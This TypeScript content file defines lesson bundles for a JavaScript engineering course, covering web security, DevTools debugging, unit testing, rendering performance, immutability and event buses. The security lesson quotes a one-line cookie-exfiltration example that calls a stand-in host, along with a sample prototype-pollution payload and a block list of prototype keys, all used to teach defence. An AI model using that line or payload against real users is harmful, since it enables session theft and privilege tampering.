import type { TopicContentBundle } from '@/content/types';
import { jsEngineeringQuestions } from '@/content/js-engineering/questions';

const qFor = (topicId: string) =>
  jsEngineeringQuestions.filter((q) => q.topicId === topicId);

export const JS_ENGINEERING_BUNDLES: TopicContentBundle[] = [
  {
    topicId: 'js-engineering/security-xss-prototype-pollution-eval',
    guide: {
      officialDefinition: {
        definition:
          'Client/Server JavaScript security relies on strict separation between untrusted data and executable code/HTML sinks (`innerHTML`, `eval`, `new Function`), defending `Object.prototype` against untrusted key paths (**Prototype Pollution**), and applying defense-in-depth (**CSP**, **`HttpOnly`**).',
        simpleExplanation:
          'Never drop user text into HTML (`innerHTML`), never pass strings to `eval` or `new Function`, use `Map` (or block `"__proto__"`, `"constructor"`, `"prototype"`) on dynamic keys, and protect cookies with `HttpOnly` + Content Security Policy.',
        specOrigin: 'engineering',
        specNote: 'Combines ECMAScript prototype rules, WHATWG DOM/CSP, and OWASP application security practices.',
      },
      keyTerms: [
        { term: 'XSS (Cross-Site Scripting)', explanation: 'Executing untrusted attacker script inside your origin via unsafe DOM/HTML sinks (`innerHTML`, `javascript:` URLs).' },
        { term: 'Prototype Pollution', explanation: 'Manipulating shared `Object.prototype` properties when naive deep merges follow `"__proto__"` or `"constructor"` keys from JSON.' },
        { term: '`eval` & `new Function`', explanation: 'String-to-code compilers granting full global/DOM access cleanly—flagged/blocked under strict Content Security Policies.' },
      ],
      basicSyntax: {
        title: 'Using Map & Object.hasOwn Safely on Dynamic Keys',
        code: `const BLOCKED_KEYS = new Set(["__proto__", "constructor", "prototype"]);
const safeDict = new Map([["viewer", ["read"]]]);
console.log(safeDict.get("toString"), safeDict.get("viewer"));`,
        output: 'undefined ["read"]',
        parts: [
          { token: 'new Map(...)', meaning: 'Completely immune to `Object.prototype` keys like `"toString"` or `"constructor"`.' },
          { token: 'BLOCKED_KEYS.has(k)', meaning: 'Rejects prototype traversal keys explicitly before writing nested object properties.' },
        ],
      },
      problemSolved:
        'Unvalidated JSON payloads, user-keyed object lookups (`PERMS[role]`), dynamic template `innerHTML`, and careless `eval` calls leave applications open to session theft, auth bypasses, and remote code execution.',
      understanding: [
        'One classic silent vulnerability is checking permissions on a plain object `PERMS[inputKey]`: if someone passes `"toString"` or `"constructor"`, JS walks up to `Object.prototype` and returns a truthy function instead of `undefined`! Using **`Map`** (`PERMS.get(inputKey)`) or **`Object.hasOwn(PERMS, inputKey)`** prevents prototype leakage immediately.',
        'Similarly, inside recursive object-merging functions, parsing untrusted JSON produces keys named `"__proto__"` cleanly as own JSON data—writing `target["__proto__"] = payload` without a blocklist mutates `Object.prototype` globally! Always block `"__proto__"`, `"constructor"`, and `"prototype"`, enforce `textContent` instead of `innerHTML`, validate HTTP(S) protocols on URLs, and pair **`HttpOnly`** cookies with a **CSP** header (`script-src` without `unsafe-eval` / `unsafe-inline`).',
      ],
      howItWorks: [
        '`JSON.parse` creates a regular own `"__proto__"` property (not prototype setter!), which recursive `for..in` / `Object.keys` merges then assign directly onto `target["__proto__"]`—triggering the setter on `Object.prototype`!',
        'Replacing dynamic string maps with `Map` or `Object.create(null)` severs the `[[Prototype]]` link completely.',
      ],
      practicalExamples: [
        {
          title: 'Safe Recursive Object Merge Guarding Prototype Keys',
          level: 'engineering',
          context: 'Block `__proto__`, `constructor`, and `prototype` cleanly before copying nested JSON objects.',
          fileName: 'safe-merge.js',
          code: `const FORBIDDEN = new Set(["__proto__", "constructor", "prototype"]);

export function safeMerge(target, source) {
  for (const key of Object.keys(source)) {
    if (!Object.hasOwn(source, key) || FORBIDDEN.has(key)) continue;
    const val = source[key];
    if (val && typeof val === "object" && !Array.isArray(val)) {
      if (!Object.hasOwn(target, key) || typeof target[key] !== "object") target[key] = {};
      safeMerge(target[key], val);
    } else {
      target[key] = val;
    }
  }
  return target;
}

const evil = JSON.parse('{"__proto__":{"admin":true},"name":"Ada"}');
console.log(safeMerge({}, evil), ({}).admin);`,
          output: '{ name: "Ada" } undefined',
          explanation: 'Blocking `__proto__`/`constructor`/`prototype` plus checking `Object.hasOwn` leaves `Object.prototype` completely untouched.',
        },
      ],
      commonMistakes: [
        {
          title: 'Thinking new Function(code) runs in a safe sandbox',
          brokenCode: `const fn = new Function("return fetch('https://evil.test?' + document.cookie)");`,
          explanation: '`new Function` runs in global scope with full `fetch`, `document`, and Web API privileges.',
          fix: 'Never execute untrusted code strings (`eval`, `new Function`, string `setTimeout`); parse structured data with `JSON.parse` or isolated workers/parsers.',
        },
      ],
      whenToUse: [
        'Use `Map` for user-keyed lookups, `textContent` for text rendering, strict `URL()` checks for redirects/links, and `HttpOnly` + CSP headers.',
      ],
      whenToAvoid: [
        'Never treat frontend JavaScript checks as a substitute for server-side authentication & authorization.',
      ],
      thingsWorthRemembering: [
        'Block `"__proto__"`, `"constructor"`, and `"prototype"` during deep object copies/merges.',
        'Prefer `new Map()` over `{}` whenever keys come from user input or network JSON.',
      ],
      documentationLinks: [
        {
          label: 'MDN: Cross-Site Scripting (XSS) Security',
          url: 'https://developer.mozilla.org/en-US/docs/Web/Security/Attacks/XSS',
          source: 'MDN',
          note: 'Explains stored/reflected/DOM XSS vectors and safe sink alternatives.',
        },
        {
          label: 'MDN: Content Security Policy (CSP)',
          url: 'https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP',
          source: 'MDN',
          note: 'Defense-in-depth HTTP policy controlling scripts and inline/eval restrictions.',
        },
      ],
      relatedTopicIds: ['js-dom/dom-creation-mutation-xss-safety', 'js-network/urls-searchparams-formdata'],
    },
    questions: qFor('js-engineering/security-xss-prototype-pollution-eval'),
  },

  {
    topicId: 'js-engineering/debugging-devtools-breakpoints-profiling',
    guide: {
      officialDefinition: {
        definition:
          'Browser and Node.js debugging tools inspect live execution frames, call stacks, closures, async stacks, and source-mapped production lines using breakpoints, conditional traps, logpoints, fail-fast invariants, and binary isolation (`git bisect`).',
        simpleExplanation:
          'Clicking expand on `console.log(obj)` shows *future* mutated state lazily, slowing guesswork down. Setting a **Conditional Breakpoint**, reading **Call Stack + Scope**, checking **Source Maps**, and shrinking failures systematically pinpoints bugs in minutes.',
        specOrigin: 'tooling-foundations',
        specNote: 'DevTools Inspector & Source Map v3 tooling conventions across Chromium/Firefox/Node Inspector.',
      },
      keyTerms: [
        { term: 'Lazy Console Object Inspection', explanation: 'DevTools reads nested object keys only when you click `>` later—use `structuredClone(obj)` or breakpoints for frozen state.' },
        { term: 'Conditional Breakpoint / Logpoint', explanation: 'Pause OR print cleanly ONLY when a condition (`id === 42`) holds, with zero edits or leaked commits.' },
        { term: 'Source Maps (`.js.map`)', explanation: 'Map minified production coordinates (`bundle.min.js:1:4829`) back to readable original TypeScript/ES module lines.' },
      ],
      basicSyntax: {
        title: 'Fail-Fast Invariants Near Data Boundaries',
        code: `function assertFinitePrice(price, label = "price") {
  if (typeof price !== "number" || !Number.isFinite(price)) {
    throw new TypeError(\`Expected finite number for \${label}, got \${String(price)}\`);
  }
  return price;
}`,
        output: 'Stops silent NaN corruption at the source with a clear diagnostic message.',
        parts: [
          { token: 'Number.isFinite(price)', meaning: 'Rejects `NaN`, `Infinity`, `-Infinity`, and non-number strings cleanly in one check.' },
        ],
      },
      problemSolved:
        'Chasing invisible `NaN` totals across 12 functions, stepping 500 times through a loop manually, or misreading lazy mutated `console.log(obj)` previews burns hours needlessly.',
      understanding: [
        'Learn to stop relying purely on scattered `console.log` prints: when debugging a loop item `#482` that turns `NaN`, setting a **Conditional Breakpoint** (`Number.isNaN(total)`) drops you directly into live Call Stack and Scope frames at that exact broken iteration. Adding **Logpoints** prints diagnostics in the console without dirtying git diffs.',
        'When errors only reproduce in complex apps, follow systematic binary isolation: strip half the inputs/modules until you hold the smallest failing snippet (a 10-line reproduction reveals bugs instantly!), or run `git bisect` across commits ($\\log_2 64 = 6$ steps!) rather than rewriting working functions blindly.',
      ],
      howItWorks: [
        'V8 Inspector pauses bytecode execution synchronously at breakpoint sites, preserving exact Lexical Environment variables, `this`, Call Stack frames, and async creator chains.',
        'Source Maps store VLQ offsets translating compiled line/column positions back to original lines in DevTools.',
      ],
      practicalExamples: [
        {
          title: 'Freezing Moment-In-Time Logs Safely Without Mutated Confusion',
          level: 'practical',
          context: 'Prevent misleading lazy DevTools expansion when diagnosing rapid in-place state mutations.',
          fileName: 'snapshot-debug.js',
          code: `export function traceSnapshot(tag, obj) {
  return { tag, snapshot: structuredClone(obj) };
}

const cart = { count: 1 };
const logEntry = traceSnapshot("before-bump", cart);
cart.count = 99;
console.log(logEntry.snapshot.count, cart.count);`,
          output: '1 99',
          explanation: 'Capturing `structuredClone` (or pausing at a breakpoint) guarantees logged values cannot silently mutate before inspection.',
        },
      ],
      commonMistakes: [
        {
          title: 'Deleting and rewriting working modules before isolating a minimal reproduction',
          brokenCode: `// Guessing blindly across 8 files simultaneously`,
          explanation: 'Changing multiple modules masks root causes and creates new regressions.',
          fix: 'Reproduce reliably -> shrink case / bisect -> inspect boundary state -> fix -> add regression unit test.',
        },
      ],
      whenToUse: [
        'Use Conditional Breakpoints, DOM Mutation Breakpoints ("Break on attribute modifications"), Pause on Caught/Uncaught Exceptions, and Network Timing tabs daily.',
      ],
      whenToAvoid: [
        'Never leave `debugger;` statements or bare unguarded secret logs (`console.log(token)`) committed to production code; avoid serving raw unauthenticated `.map` files openly if hiding proprietary source.',
      ],
      thingsWorthRemembering: [
        'DevTools expands nested objects LAZILY when clicked—use breakpoints or `structuredClone` for exact snapshots.',
        'Fail fast near dirty data boundaries so `NaN`/`undefined` cannot silently ripple downstream.',
      ],
      documentationLinks: [
        {
          label: 'MDN: JavaScript Debugging Overview',
          url: 'https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide/Using_debuggers',
          source: 'MDN',
          note: 'Explains breakpoints, stepping, call stacks, and watch expressions.',
        },
      ],
      relatedTopicIds: ['js-errors/built-in-errors-try-catch', 'js-engineering/testing-unit-mocking-boundaries'],
    },
    questions: qFor('js-engineering/debugging-devtools-breakpoints-profiling'),
  },

  {
    topicId: 'js-engineering/testing-unit-mocking-boundaries',
    guide: {
      officialDefinition: {
        definition:
          'Automated unit testing verifies observable behavior and edge contracts in isolation using Arrange-Act-Assert structure, deterministic dependency injection (clocks/fetch/random), and mock boundaries that preserve refactor freedom.',
        simpleExplanation:
          'Good tests verify **what your code outputs and rejects**—not how private loops were written inside—and inject time (`nowMs = Date.now()`) or network (`fetchFn`) as optional parameters so tests stay fast, deterministic, and isolated.',
        specOrigin: 'engineering',
        specNote: 'Framework-agnostic JavaScript testing principles applicable cleanly across Vitest, Jest, and Node `node:test`.',
      },
      keyTerms: [
        { term: 'Dependency Injection', explanation: 'Passing `nowMs = Date.now()` or `fetchImpl = fetch` cleanly lets tests stay synchronous and deterministic with zero messy globals.' },
        { term: 'Arrange-Act-Assert (AAA)', explanation: 'Create fresh test fixtures, invoke the target behavior once, and assert observable return values or thrown errors.' },
        { term: 'Test Isolation', explanation: 'Tests never depend on prior tests’ mutations; shared state resets cleanly before every test case.' },
      ],
      basicSyntax: {
        title: 'Injectable Clock & Async Rejection Testing Pattern',
        code: `function isExpired(expiresAtMs, nowMs = Date.now()) {
  return nowMs >= expiresAtMs;
}
console.log(isExpired(1000, 999), isExpired(1000, 1000));`,
        output: 'false true',
        parts: [
          { token: 'nowMs = Date.now()', meaning: 'Ergonomic default for real code; exact deterministic control inside tests.' },
        ],
      },
      problemSolved:
        'Tests tied tightly to private implementation details break whenever clean refactors occur, shared global caches cause order-dependent flaky CI runs, and missing `await` lets broken async code report false greens.',
      understanding: [
        'Design modules around a **functional core and imperative shell**: keep business rules (pricing, formatting, permission checks, validation) pure and inject clocks, random seeds, or `fetch` adapters at the edges. That lets unit tests exercise boundary conditions (`nowMs === expiresAtMs`, negative numbers, empty arrays, invalid UTF-8 strings) in microseconds cleanly.',
        'Always verify async negative tests CAN fail! One classic bug is writing `try { await fn(); } catch { pass(); }` without failing right after `await fn()` succeeds—so when `fn()` stops throwing, the test silently passes! Always use `await expect(...).rejects.toThrow(...)` or explicitly throw after an unexpected resolution.',
      ],
      howItWorks: [
        'Test runners execute independent test cases cleanly with isolated fixtures (`beforeEach`/`afterEach` restoring spies/timers) and clear error assertions.',
        'System boundaries (HTTP `fetch`, real OS timers, storage) are stubbed cleanly rather than mocking small pure helper math internally.',
      ],
      practicalExamples: [
        {
          title: 'Tiny Deterministic Async Rejection Assertion Helper',
          level: 'practical',
          context: 'Verify async failures cleanly without risking silent false-positive test passes.',
          fileName: 'async-assert-helper.js',
          code: `export async function assertRejects(runAsync, expectedText) {
  try {
    await runAsync();
  } catch (err) {
    const msg = err instanceof Error ? err.message : String(err);
    if (!msg.includes(expectedText)) {
      throw new Error(\`Expected error including "\${expectedText}", got "\${msg}"\`);
    }
    return true;
  }
  throw new Error("Expected promise to reject, but it resolved cleanly!");
}

console.log(typeof assertRejects);`,
          output: '"function"',
          explanation: 'Placing the explicit `throw new Error(...)` right after `try/catch` guarantees resolved promises never silently pass rejection checks.',
        },
      ],
      commonMistakes: [
        {
          title: 'Sharing a mutable global array or cache across sequential tests',
          brokenCode: `const cache = new Map();
it("test 1", () => { cache.set("k", 1); });
it("test 2", () => { expect(cache.size).toBe(0); }); // Fails unless run alone!`,
          explanation: 'State leaked from Test 1 breaks Test 2 whenever tests reorder.',
          fix: 'Instantiate fresh instances inside each test or reset cleanly inside `beforeEach`.',
        },
      ],
      whenToUse: [
        'Test edge inputs (`null`, `0`, `""`, empty arrays, boundary timestamps, error branches) and decouple clocks/network via parameters.',
      ],
      whenToAvoid: [
        'Avoid testing private helper structure directly or mocking every internal function—test public module contracts cleanly.',
      ],
      thingsWorthRemembering: [
        'Inject external effects (`nowMs`, `fetchImpl`, storage adapters) cleanly so business rules test deterministically.',
        'Always verify rejection assertions fail loudly when the promise unexpectedly resolves.',
      ],
      documentationLinks: [
        {
          label: 'Node.js Test Runner Documentation',
          url: 'https://nodejs.org/api/test.html',
          source: 'Node.js',
          note: 'Official built-in JavaScript test runner covering assertions, mocks, and timers.',
        },
      ],
      relatedTopicIds: ['js-engineering/debugging-devtools-breakpoints-profiling', 'js-engineering/functional-patterns-and-immutability'],
    },
    questions: qFor('js-engineering/testing-unit-mocking-boundaries'),
  },

  {
    topicId: 'js-engineering/performance-dom-paint-memory-leaks',
    guide: {
      officialDefinition: {
        definition:
          'Frontend runtime performance centers on avoiding main-thread **Long Tasks** (>50ms blocking INP responsiveness), eliminating forced synchronous DOM reflows (**layout thrashing**), animating GPU compositor properties, and bounding/tearing down retained closures & listeners.',
        simpleExplanation:
          'Micro-optimizing `for` vs `forEach` on 10 items saves nothing if your page interleaves DOM measurements with style updates 300 times (**layout thrashing**), leaks open modal `window` listeners, or caches entries unboundedly in RAM.',
        specOrigin: 'engineering',
        specNote: 'Combines Browser Layout/Paint/Compositor pipeline behavior with ECMAScript GC reachability & Map/WeakMap caches.',
      },
      keyTerms: [
        { term: 'Layout Thrashing', explanation: 'Interleaving style writes (`el.style.width = ...`) with geometric reads (`el.offsetWidth`, `getBoundingClientRect`) forcing synchronous layout recalculation repeatedly.' },
        { term: 'Long Task (>50ms)', explanation: 'Any synchronous JS block holding the main thread over 50ms—delaying user clicks/typing (**INP**).' },
        { term: 'Memory Leak (Retention)', explanation: 'Detached DOM nodes or closures kept unintentionally alive by forgotten `window` listeners, active timers, observers, or uncapped module `Map`s.' },
      ],
      basicSyntax: {
        title: 'Batching DOM Reads Before Writes',
        code: `const widths = items.map((el) => el.measure()); // Phase 1: ALL reads
items.forEach((el, i) => el.setWidth(widths[i] + 10)); // Phase 2: ALL writes`,
        output: 'Forces at most ONE layout recalculation cleanly instead of N forced reflows.',
        parts: [
          { token: 'Phase 1: ALL reads', meaning: 'Reads existing geometry before styles become dirty.' },
          { token: 'Phase 2: ALL writes', meaning: 'Defers single layout computation until browser render tick.' },
        ],
      },
      problemSolved:
        'Sluggish scroll/animation frames caused by forced synchronous layouts, growing tab RAM across repeated feature opens/closes, and bloated caches degrade responsiveness noticeably for real users.',
      understanding: [
        'Understand the browser frame pipeline (**JS -> Style -> Layout -> Paint -> Composite**): changing `width`/`top`/`left` forces Layout + Paint, whereas CSS `transform` and `opacity` run cleanly on the GPU Compositor without recalculating layout geometry! Worse, reading `offsetWidth` or `getBoundingClientRect()` right AFTER modifying styles forces the browser to pause JS and recalculate layout synchronously right then (**forced reflow**). Batch all measurements BEFORE writes cleanly.',
        'Equally critical is preventing memory retention: audit any `addEventListener`, `setInterval`, `IntersectionObserver`, or module cache created when opening dialogs or tabs—disconnect them cleanly (`AbortController`, `clearInterval`, `disconnect()`) and cap long-lived caches with bounded eviction (LRU) or `WeakMap`.',
      ],
      howItWorks: [
        'Writing a style flags the DOM layout tree dirty; reading geometric layout metrics synchronously forces immediate layout computation to return accurate pixels.',
        'GC reclaims detached closures and DOM subtrees ONLY when zero paths connect them back to global/host GC roots (`window`, timers, open streams, module `Map`s).',
      ],
      practicalExamples: [
        {
          title: 'Bounded LRU Cache Preventing Unbounded Heap Growth',
          level: 'engineering',
          context: 'Evict oldest entries automatically once cache reaches `maxEntries` rather than filling RAM forever.',
          fileName: 'lru-cache.js',
          code: `export function createLruCache(maxEntries = 100) {
  const map = new Map();
  return {
    get(k) {
      if (!map.has(k)) return undefined;
      const v = map.get(k);
      map.delete(k);
      map.set(k, v);
      return v;
    },
    set(k, v) {
      if (map.has(k)) map.delete(k);
      else if (map.size >= maxEntries) map.delete(map.keys().next().value);
      map.set(k, v);
    },
    size: () => map.size,
  };
}

const c = createLruCache(2);
c.set("a", 1); c.set("b", 2); c.set("c", 3);
console.log(c.size(), c.get("a"), c.get("c"));`,
          output: '2 undefined 3',
          explanation: 'Abusing unbounded module `Map` memoizers leaks RAM indefinitely; bounded `Map` LRU caps growth cleanly in O(1).',
        },
      ],
      commonMistakes: [
        {
          title: 'Reading offsetHeight and writing style.height inside the same loop',
          brokenCode: `cards.forEach((c) => { c.style.height = (c.offsetHeight + 20) + "px"; });`,
          explanation: 'Forces synchronous layout recalculation on every iteration.',
          fix: 'Separate ALL geometric reads into a list first, THEN apply all style writes.',
        },
      ],
      whenToUse: [
        'Profile DevTools Performance first, eliminate >50ms Long Tasks and forced reflows, animate `transform`/`opacity`, and cap caches + clean up listeners/observers.',
      ],
      whenToAvoid: [
        'Don’t rewrite clear linear loops into unreadable micro-tricks without profiling real bottlenecks first.',
      ],
      thingsWorthRemembering: [
        'Batch DOM geometry reads BEFORE DOM style writes to avoid layout thrashing.',
        'Always cap long-lived caches (`Map` LRU / `WeakMap`) and tear down listeners, timers, and observers cleanly.',
      ],
      documentationLinks: [
        {
          label: 'MDN: Rendering Performance & Avoiding Reflows',
          url: 'https://developer.mozilla.org/en-US/docs/Web/Performance/Guides/CSS_JavaScript_animation_performance',
          source: 'MDN',
          note: 'Explains layout, paint, compositor layers (`transform`/`opacity`), and reflow minimization.',
        },
      ],
      relatedTopicIds: ['js-dom/timers-raf-and-web-workers', 'js-collections/weakmap-and-weakset'],
    },
    questions: qFor('js-engineering/performance-dom-paint-memory-leaks'),
  },

  {
    topicId: 'js-engineering/functional-patterns-and-immutability',
    guide: {
      officialDefinition: {
        definition:
          'Immutable update patterns return new root containers while reusing untouched nested objects/arrays (**structural sharing**), complemented in ES2023+ by non-mutating Array methods (`.toSorted()`, `.toReversed()`, `.toSpliced()`, `.with()`).',
        simpleExplanation:
          'Changing state cleanly does NOT mean deep-cloning 5,000 unrelated items every time one toggle switches. Copy ONLY the nested branch along the edited path (**structural sharing**), use `.toSorted()` / `.with()`, and keep `.reduce()` fast cleanly.',
        specOrigin: 'ecmascript',
        specNote: 'ECMA-262 ES2023 Change-Array-by-Copy methods (`toSorted`, `toReversed`, `toSpliced`, `with`) & spread semantics.',
      },
      keyTerms: [
        { term: 'Structural Sharing', explanation: 'Copying only modified containers along `root -> path` so untouched sibling arrays/objects stay strictly equal (`===`) cleanly in O(1).' },
        { term: 'ES2023 Copy Methods', explanation: '`arr.toSorted()`, `arr.toReversed()`, `arr.toSpliced()`, `arr.with(idx, val)` return new arrays without mutating the source array.' },
        { term: 'O(n^2) `.reduce({ ...acc })` Trap', explanation: 'Spreading an entire accumulator object on every loop iteration copies $1+2+...+n$ keys needlessly—mutate fresh local state cleanly inside a pure function!' },
      ],
      basicSyntax: {
        title: 'Nested Immutability & ES2023 Array Copy Updates',
        code: `const nextState = {
  ...state,
  prefs: { ...state.prefs, theme: "dark" },
};
const ranked = scores.toSorted((a, b) => b - a);`,
        output: 'Only modified state.prefs changes identity; scores stays untouched cleanly.',
        parts: [
          { token: '...state.prefs', meaning: 'Copies inner nested object cleanly so `state.prefs` never mutates through shallow aliasing.' },
          { token: 'scores.toSorted(...)', meaning: 'ES2023 non-mutating counterpart to `Array.prototype.sort`.' },
        ],
      },
      problemSolved:
        'Shallow top-level spreads (`{ ...user }`) silently share nested objects causing spooky mutations across unrelated screens, legacy `.sort()` mutates props/arrays in place, and naive `reduce({ ...acc })` turns medium lists into $O(n^2)$ memory bottlenecks.',
      understanding: [
        'Shallow copy (`{ ...state }` or `[...items]`) only clones ONE level! Modifying `next.settings.theme = "dark"` without ALSO copying `state.settings` mutates the original state silently. Instead, spread every container along the modified path (`{ ...state, settings: { ...state.settings, theme: "dark" } }`) while keeping huge siblings like `state.items` shared identically (`next.items === state.items`).',
        'For collection pipelines, know both trade-offs: keep caller arguments **strictly untouched**, prefer ES2023 `.toSorted()`/`.with()` over mutating `.sort()`, and inside large aggregations (`200,000` records) mutate a fresh local accumulator inside the pure helper instead of spreading `{ ...acc }` inside `.reduce()` 200,000 times!',
      ],
      howItWorks: [
        'Object/array spread creates a fresh shallow container copying enumerable own keys (`O(keys at that level)`), letting untouched child pointers be reused safely.',
        'When any node’s reference changes strictly down the updated branch, simple `prevNode === nextNode` pointer checks tell callers cleanly where data changed.',
      ],
      practicalExamples: [
        {
          title: 'Replacing Nested Items Immutably With Structural Sharing',
          level: 'practical',
          context: 'Update one item in a list cleanly while keeping untouched item references stable.',
          fileName: 'immutable-list-update.js',
          code: `export function updateItemPrice(items, targetId, nextPrice) {
  return items.map((item) =>
    item.id === targetId ? { ...item, price: nextPrice } : item
  );
}

const a = { id: 1, price: 10 };
const b = { id: 2, price: 20 };
const updated = updateItemPrice([a, b], 2, 25);
console.log(updated[0] === a, updated[1] === b, updated[1].price);`,
          output: 'true false 25',
          explanation: '`updated[0] === a` proves untouched items keep exact identity while only the changed record gets replaced.',
        },
      ],
      commonMistakes: [
        {
          title: 'Doing { ...acc } inside Array.prototype.reduce over large lists',
          brokenCode: `items.reduce((acc, x) => ({ ...acc, [x.id]: x }), {}); // O(n^2) key copies!`,
          explanation: 'Copying ALL accumulated keys on every iteration slows dramatically past a few thousand items.',
          fix: 'Mutate a fresh local object inside the helper (`const map = {}; for (const x of items) map[x.id] = x; return map;`) or use `Object.fromEntries`.',
        },
      ],
      whenToUse: [
        'Use nested spreads, `.map`/`.filter`/`.toSorted`/`.with`, and `structuredClone` (for full independent copies) whenever state predictability matters.',
      ],
      whenToAvoid: [
        'Don’t spread accumulators repeatedly inside large `.reduce()` loops—prefer local mutation of a brand-new local `Map`/`Object` returned at the end.',
      ],
      thingsWorthRemembering: [
        'Structural sharing updates ONLY the edited path cleanly so untouched objects keep `===` reference identity.',
        'ES2023 `.toSorted()`, `.toReversed()`, `.toSpliced()`, and `.with()` never mutate the original array.',
      ],
      documentationLinks: [
        {
          label: 'MDN: Array.prototype.toSorted()',
          url: 'https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Array/toSorted',
          source: 'MDN',
          note: 'Official ES2023 immutable copy-and-sort documentation.',
        },
      ],
      relatedTopicIds: ['week-1/shallow-copy', 'js-arrays/basics-indexing-mutability'],
    },
    questions: qFor('js-engineering/functional-patterns-and-immutability'),
  },

  {
    topicId: 'js-engineering/event-emitter-pub-sub-architecture',
    guide: {
      officialDefinition: {
        definition:
          'Publish-Subscribe (Event Emitter) architecture decouples event producers from independent consumers using named channels (`on`, `off`, `once`, `emit`) backed by per-channel listener collections and explicit unsubscribe teardowns.',
        simpleExplanation:
          'Instead of wiring `checkout()` directly to 6 unrelated modules (email, inventory, analytics, toast UI), components publish one `"order:completed"` event on a lightweight Event Bus while interested modules subscribe (`on`) and cleanly unsubscribe on teardown.',
        specOrigin: 'engineering',
        specNote: 'Architectural pattern spanning DOM `EventTarget`, Node.js `EventEmitter`, and client Pub/Sub buses.',
      },
      keyTerms: [
        { term: 'Returning `unsubscribe()`', explanation: 'Having `bus.on(ev, fn)` return `() => bus.off(ev, fn)` avoids leaks with anonymous listeners cleanly.' },
        { term: 'Listener Snapshot on `emit()`', explanation: 'Iterating `[...listeners]` guarantees `.once()` or `off()` calls during an emission never skip adjacent listeners.' },
        { term: '`wrap.original = fn`', explanation: 'Lets `bus.off(ev, originalFn)` cancel pending `.once()` wrappers even before they ever fire.' },
      ],
      basicSyntax: {
        title: 'Subscribing, Emitting, and Cleaning Up Safely',
        code: `const stop = bus.on("toast:show", (msg) => renderBanner(msg));
bus.emit("toast:show", "Saved!");
stop();`,
        output: 'Emits "Saved!" once; stop() tears down listener cleanly.',
        parts: [
          { token: 'const stop = bus.on(...)', meaning: 'Returns clean idempotent cleanup closure so callers never retain orphaned references.' },
          { token: 'bus.emit(ev, data)', meaning: 'Snapshots active listeners for `ev` and notifies each with `data` cleanly.' },
        ],
      },
      problemSolved:
        'Tightly coupled modules calling dozens of direct imports become hard to maintain, while naive event arrays skip listeners during `.once()` self-removal, fail on `off(ev, originalHandler)`, and leak memory forever without teardown.',
      understanding: [
        'An Event Bus brings three subtle edge cases every engineer should handle deliberately: first, **snapshotting during `emit()`**. If listener #1 calls `.off()` (such as a `.once()` wrapper removing itself!) while looping straight through the live array, index #1 shifts left cleanly and listener #2 gets silently skipped! Always iterate `[...set]`.',
        'Second, store listeners per event in a **`Set`** (ignoring accidental duplicate additions of the same handler and making `.delete(fn)` O(1)) inside a `Map`, deleting empty `Set` buckets when `size === 0` so unused event channels release memory too. Third, annotate `.once()` wrappers (`wrap.original = fn`) so `bus.off(event, originalHandler)` cancels unfired one-shot listeners reliably.',
      ],
      howItWorks: [
        '`Map<eventName, Set<Function>>` keeps distinct handler sets isolated cleanly per event string.',
        'On `emit(event, payload)`, `[...set]` creates a shallow iterator snapshot while `unsubscribe()` closes safely over `() => off(event, fn)`.',
      ],
      practicalExamples: [
        {
          title: 'Production Event Bus With Set, Snapshot Emit & Unsubscribe Return',
          level: 'engineering',
          context: 'Decouple unrelated modules cleanly without framework dependencies or leaked subscriptions.',
          fileName: 'event-bus.js',
          code: `export function createEventBus() {
  const channels = new Map();
  function off(event, fn) {
    const set = channels.get(event);
    if (!set) return;
    set.delete(fn);
    if (set.size === 0) channels.delete(event);
  }
  function on(event, fn) {
    if (!channels.has(event)) channels.set(event, new Set());
    channels.get(event).add(fn);
    return () => off(event, fn);
  }
  function emit(event, payload) {
    const set = channels.get(event);
    if (!set) return 0;
    const snap = [...set];
    for (const fn of snap) fn(payload);
    return snap.length;
  }
  return { on, off, emit };
}

const bus = createEventBus();
const logs = [];
const unsub = bus.on("ping", (x) => logs.push(x));
bus.emit("ping", 42);
unsub();
console.log(logs, bus.emit("ping", 99));`,
          output: '[42] 0',
          explanation: 'Snapshots prevent skipped listeners during emissions while returned `unsub()` prevents memory retention.',
        },
      ],
      commonMistakes: [
        {
          title: 'Iterating the mutable listener array directly while .once() splices/filters it',
          brokenCode: `for (let i = 0; i < listeners.length; i++) listeners[i](); // Skips i+1 if listener[i] runs off()!`,
          explanation: 'Mutating an active array shifts remaining listeners backward by 1 slot.',
          fix: 'Always snapshot `[...listeners]` before the loop.',
        },
      ],
      whenToUse: [
        'Use Pub/Sub event emitters for cross-module notifications (`auth:expired`, `toast:show`, `shortcut:pressed`) with explicit cleanup.',
      ],
      whenToAvoid: [
        'Don’t scatter global events where direct function calls or explicit return values make data flow vastly clearer and easier to trace.',
      ],
      thingsWorthRemembering: [
        'Snapshot listeners (`[...set]`) inside `emit()` so unsubscribing mid-emit never skips peers.',
        'Always pair `on()`/`once()` subscriptions with teardown (`unsubscribe()` or `AbortSignal`).',
      ],
      documentationLinks: [
        {
          label: 'MDN: EventTarget (Native JS Event Bus)',
          url: 'https://developer.mozilla.org/en-US/docs/Web/API/EventTarget',
          source: 'MDN',
          note: 'Standard EventTarget interface for custom events cleanly available in Browsers & Node.js.',
        },
      ],
      relatedTopicIds: ['js-dom/event-delegation-and-defaults', 'js-engineering/performance-dom-paint-memory-leaks'],
    },
    questions: qFor('js-engineering/event-emitter-pub-sub-architecture'),
  },
];
